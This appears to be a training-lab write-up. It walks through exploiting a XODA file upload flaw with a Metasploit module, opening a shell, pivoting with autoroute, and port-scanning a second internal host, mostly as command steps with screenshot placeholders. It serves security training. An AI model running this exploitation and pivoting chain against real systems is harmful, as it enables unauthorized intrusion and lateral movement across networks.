# T1046 : Network Service Scanning

## Lab Environment

In this lab, we are given access to a Kali machine. There are two target machines, one on the same network i.e. **demo1.ine.local**. This target machine is vulnerable and can be exploited using the following information. Use this information to retrieve services running on the second target machine and complete the mission!

**Vulnerability Information**

**Vulnerability:** XODA File Upload Vulnerability

**Metasploit module:** exploit/unix/webapp/xoda\_file\_upload

**Objective:** - Identify the ports open on the second target machine using appropriate Metasploit modules. - Write a bash script to scan the ports of the second target machine. - Upload the nmap static binary to the target machine and identify the services running on the second target machine.

## Tools

The best tools for this lab are:

* Metasploit
* Bash
* Terminal
* Nmap

## Writeup

<pre class="language-sh"><code class="lang-sh"><strong>ping -c 1 demo1.ine.local
</strong></code></pre>

<figure><img src="../../../../.gitbook/assets/image (178).png" alt=""><figcaption></figcaption></figure>

```sh
nmap -p- -sSVC --min-rate 7000 -n -Pn demo1.ine.local -vvv -oN escaneo.txt
```

<figure><img src="../../../../.gitbook/assets/image (179).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../.gitbook/assets/image (180).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
```

<figure><img src="../../../../.gitbook/assets/image (181).png" alt=""><figcaption></figcaption></figure>

```sh
search xoda
```

<figure><img src="../../../../.gitbook/assets/image (182).png" alt=""><figcaption></figcaption></figure>

```sh
use 0
```

<figure><img src="../../../../.gitbook/assets/image (183).png" alt=""><figcaption></figcaption></figure>

```sh
show options
```

<figure><img src="../../../../.gitbook/assets/image (184).png" alt=""><figcaption></figcaption></figure>

```sh
set rhosts demo1.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (185).png" alt=""><figcaption></figcaption></figure>

```sh
set lhost 192.167.32.2
```

<figure><img src="../../../../.gitbook/assets/image (188).png" alt=""><figcaption></figcaption></figure>

```sh
set targeturi /
```

<figure><img src="../../../../.gitbook/assets/image (186).png" alt=""><figcaption></figcaption></figure>

```sh
run
```

<figure><img src="../../../../.gitbook/assets/image (187).png" alt=""><figcaption></figcaption></figure>

```sh
shell
```

<figure><img src="../../../../.gitbook/assets/image (189).png" alt=""><figcaption></figcaption></figure>

```sh
run autoroute -s 192.82.109.2
```

<figure><img src="../../../../.gitbook/assets/image (190).png" alt=""><figcaption></figcaption></figure>

```sh
background
```

<figure><img src="../../../../.gitbook/assets/image (191).png" alt=""><figcaption></figcaption></figure>

```sh
use auxiliary/scanner/portscan/tcp
```

<figure><img src="../../../../.gitbook/assets/image (192).png" alt=""><figcaption></figcaption></figure>

```
set RHOSTS 192.82.109.3
```

<figure><img src="../../../../.gitbook/assets/image (193).png" alt=""><figcaption></figcaption></figure>

```sh
set verbose false
```

<figure><img src="../../../../.gitbook/assets/image (194).png" alt=""><figcaption></figcaption></figure>

```sh
set ports 1-1000
```

<figure><img src="../../../../.gitbook/assets/image (195).png" alt=""><figcaption></figcaption></figure>

```sh
run
```

<figure><img src="../../../../.gitbook/assets/image (196).png" alt=""><figcaption></figcaption></figure>

## Questions:

**How many services are running on the second target machine?**  **-->** 3
